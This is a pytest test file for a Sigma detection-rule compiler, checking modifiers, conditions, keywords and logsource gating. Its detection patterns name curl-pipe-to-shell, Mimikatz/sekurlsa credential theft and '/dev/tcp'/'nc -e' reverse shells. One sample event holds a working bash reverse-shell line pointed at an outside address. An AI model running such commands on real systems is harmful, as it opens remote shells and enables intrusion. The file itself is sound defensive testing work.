import pytest
import yaml

from cgsie.detection.sigma import RuleError, compile_rule
from cgsie.event import finalize


def rule(det, ls=None):
    return compile_rule({"title": "t", "id": "t", "logsource": ls or {"product": "any"}, "detection": det})


def ev(**kw):
    return finalize({k.replace("__", "."): v for k, v in kw.items()})


def test_modifiers():
    r = rule({"s": {"process.command_line|contains|all": ["curl", "|", "sh"]}, "condition": "s"})
    assert r.matches(ev(process__command_line="curl x | sh"))
    assert not r.matches(ev(process__command_line="curl x"))
    assert rule({"s": {"Image|endswith": "\\cmd.exe"}, "condition": "s"}).matches(ev(process__executable="C:\\W\\CMD.EXE"))
    assert rule({"s": {"source.ip|cidr": "10.0.0.0/8"}, "condition": "s"}).matches(ev(source__ip="10.2.3.4"))
    assert rule({"s": {"n|gte": 5}, "condition": "s"}).matches(ev(n=7))
    assert rule({"s": {"x|re": "^a.c$"}, "condition": "s"}).matches(ev(x="abc"))
    assert rule({"s": {"x|base64offset|contains": "whoami"}, "condition": "s"}).matches(
        ev(x="cG93ZXJzaGVsbCB3aG9hbWk="))  # base64("powershell whoami")
    assert rule({"s": {"x|exists": True}, "condition": "s"}).matches(ev(x=1))
    assert rule({"s": {"CommandLine|windash|contains": " -enc "}, "condition": "s"}).matches(
        ev(process__command_line="ps /enc AAA"))


def test_wildcards_and_case():
    r = rule({"s": {"user.name": "adm*"}, "condition": "s"})
    assert r.matches(ev(user__name="Administrator"))
    assert not r.matches(ev(user__name="root"))


def test_conditions():
    det = {"sel_a": {"a": 1}, "sel_b": {"b": 2}, "filter": {"c": 3}, "condition": "1 of sel_* and not filter"}
    r = rule(det)
    assert r.matches(ev(a=1)) and r.matches(ev(b=2))
    assert not r.matches(ev(a=1, c=3))
    r = rule({**det, "condition": "all of sel_*"})
    assert r.matches(ev(a=1, b=2)) and not r.matches(ev(a=1))
    r = rule({**det, "condition": "(sel_a or sel_b) and not filter"})
    assert r.matches(ev(b=2)) and not r.matches(ev(b=2, c=3))


def test_keywords():
    r = rule({"kw": ["*mimikatz*", "sekurlsa"], "condition": "kw"})
    assert r.matches(ev(message="running Mimikatz now"))


def test_errors():
    with pytest.raises(RuleError):
        rule({"s": {"a": 1}, "condition": "missing"})
    with pytest.raises(RuleError):
        rule({"s": {"a": 1}, "condition": "s | count() > 5"})


def test_logsource_gating():
    r = rule({"s": {"event.action": "ssh_login"}, "condition": "s"}, {"product": "linux", "service": "sshd"})
    assert r.matches(ev(event__dataset="linux.auth", process__name="sshd", event__action="ssh_login"))
    assert not r.matches(ev(event__dataset="web.access", event__action="ssh_login"))


def test_real_sigmahq_rule_shape():
    doc = yaml.safe_load("""
title: Linux Reverse Shell Indicator
id: 83dcd9f6-9ca8-4af7-a16e-a1c7a6b51871
status: test
logsource: {product: linux}
detection:
  selection:
    CommandLine|contains: ['/dev/tcp/', 'nc -e']
  condition: selection
level: critical
tags: [attack.execution, attack.t1059.004]
""")
    r = compile_rule(doc)
    assert r.mitre == ["T1059.004"] and r.risk == 100
    assert r.matches(ev(event__dataset="linux.auth", process__command_line="bash -i >& /dev/tcp/1.1.1.1/1"))
